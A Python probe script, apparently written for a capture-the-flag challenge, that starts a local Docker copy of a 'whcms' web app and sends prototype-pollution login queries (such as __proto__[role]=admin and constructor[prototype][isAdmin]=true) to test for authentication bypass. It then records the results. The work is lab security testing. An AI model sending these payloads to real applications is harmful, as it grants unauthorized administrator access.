#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import hashlib
import http.client
import json
import os
import shutil
import sqlite3
import subprocess
import time
import urllib.parse


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "pp_query_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex08-pp-query"
PORT = 18109
HOOK_LOG = OUT / "pp_hook.log"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(path: Path):
    for p in path.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def request(method, path, body=None, headers=None, timeout=5):
    headers = dict(headers or {})
    if isinstance(body, str):
        body = body.encode()
    if body is not None:
        headers.setdefault("Content-Length", str(len(body)))
    conn = http.client.HTTPConnection("127.0.0.1", PORT, timeout=timeout)
    conn.request(method, path, body=body, headers=headers)
    res = conn.getresponse()
    data = res.read()
    conn.close()
    return {
        "method": method,
        "path": path,
        "status": res.status,
        "headers": dict(res.getheaders()),
        "body_len": len(data),
        "body_prefix": data[:300].decode("utf-8", "replace"),
    }


def seed_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(seed / rel, RUNTIME / rel)
    conn = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    conn.execute("update users set password_hash=? where username='reader'", (hashlib.sha256(b"readerpw").hexdigest(),))
    conn.commit()
    conn.close()
    chmod_tree(OUT)


def start_stack():
    run(["docker", "rm", "-f", NAME])
    subprocess.run(["python3", str(ATTEMPT / "patch_web_pp.py")], cwd=CHAL, check=True)
    if HOOK_LOG.exists():
        HOOK_LOG.unlink()
    sh = """
set -euo pipefail
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-08/pp_query_probe/signer.stdout 2> /work/solve/attempt-codex-08/pp_query_probe/signer.stderr &
gosu whcms /app/bin/whws > /work/solve/attempt-codex-08/pp_query_probe/whws.stdout 2> /work/solve/attempt-codex-08/pp_query_probe/whws.stderr &
gosu whcms /work/solve/attempt-codex-08/whcms-web-pp-hooked > /work/solve/attempt-codex-08/pp_query_probe/web.stdout 2> /work/solve/attempt-codex-08/pp_query_probe/web.stderr &
sleep 300
""".strip()
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "-p", f"127.0.0.1:{PORT}:3000",
        "-v", f"{CHAL}:/work",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "-e", f"WHCMS_PP_HOOK_LOG=/work/solve/attempt-codex-08/pp_query_probe/pp_hook.log",
        "--entrypoint", "/bin/bash", IMAGE, "-lc", sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    for _ in range(80):
        try:
            if request("GET", "/", timeout=1)["status"] == 200:
                return proc
        except Exception:
            pass
        if proc.poll() is not None:
            break
        time.sleep(0.25)
    raise RuntimeError("stack not ready")


def main():
    seed_runtime()
    proc = None
    result = {"cases": []}
    raw_queries = [
        "__proto__[role]=admin&__proto__[username]=whale&__proto__[authenticated]=true&__proto__[isAdmin]=true",
        "constructor[prototype][role]=admin&constructor[prototype][username]=whale&constructor[prototype][authenticated]=true&constructor[prototype][isAdmin]=true",
        "username[__proto__][role]=admin&username=reader&password=readerpw",
        "username=reader&password=readerpw&role=admin&isAdmin=true&authenticated=true",
        "username=whale&password[x]=y&password[__proto__][toString]=readerpw",
    ]
    try:
        proc = start_stack()
        for q in raw_queries:
            before = request("GET", "/dashboard")
            login = request("GET", "/login?" + q)
            dash = request("GET", "/dashboard")
            bad = request("GET", "/dashboard", headers={"Cookie": "sid=bad"})
            result["cases"].append({"query": q, "before": before, "login": login, "after": dash, "bad_cookie": bad})
        time.sleep(1)
        result["hook_log"] = HOOK_LOG.read_text(errors="replace") if HOOK_LOG.exists() else ""
        result["web_stderr"] = (OUT / "web.stderr").read_text(errors="replace") if (OUT / "web.stderr").exists() else ""
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()
    result["interesting"] = [
        {"query": c["query"], "login_status": c["login"]["status"], "after": c["after"]["status"], "bad": c["bad_cookie"]["status"], "set_cookie": c["login"]["headers"].get("Set-Cookie", "")}
        for c in result["cases"]
        if c["after"]["status"] != 302 or c["bad_cookie"]["status"] != 302 or c["login"]["headers"].get("Set-Cookie")
    ]
    (OUT / "report.json").write_text(json.dumps(result, indent=2))
    poll_lines = [line for line in result.get("hook_log", "").splitlines() if "__proto__" in line or "constructor" in line or "proto {\"" in line]
    print(json.dumps({"cases": len(result["cases"]), "interesting": result["interesting"], "pollution_log_lines": poll_lines[:40]}, indent=2))


if __name__ == "__main__":
    main()
